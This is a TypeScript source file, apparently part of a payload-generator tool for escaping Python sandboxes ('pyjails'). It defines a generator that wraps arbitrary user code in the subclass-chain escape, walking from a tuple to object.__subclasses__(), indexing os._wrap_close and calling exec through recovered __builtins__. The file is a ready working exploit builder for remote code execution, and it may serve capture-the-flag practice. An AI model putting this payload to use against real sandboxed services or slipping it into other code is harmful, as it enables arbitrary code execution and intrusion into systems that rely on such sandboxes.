import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';
import { escapePyString } from '../../utils/escapePyString';

/**
 * The classic pyjail escape via ().__class__.__bases__[0].__subclasses__()
 * to walk the class hierarchy and recover __builtins__ or import modules.
 *
 * Wraps the user's code in a subclass chain payload that recovers builtins
 * and calls exec() with the escaped user code.
 *
 * The default index 130 targets os._wrap_close in CPython 3.11 —
 * one of the most portable targets for this technique.
 */
export const subclassChainRCEGenerator: PayloadGenerator = {
  name: 'subclassChainRCE',
  description:
    'Classic jail escape via ()->__class__->__bases__[0]->__subclasses__() '
    + 'to recover __builtins__ and execute arbitrary code.',
  category: 'composite',
  generate: (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
    if (!code) return null;

    const escaped = escapePyString(code);
    // Default index 130 = os._wrap_close in CPython 3.11 (one of the most portable subclass targets)
    const payload = `().__class__.__bases__[0].__subclasses__()[130].__init__.__globals__['__builtins__']['exec']('${escaped}')`;

    if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

    return {
      payload,
      technique: 'Subclass Chain RCE',
      category: 'composite',
    };
  },
};
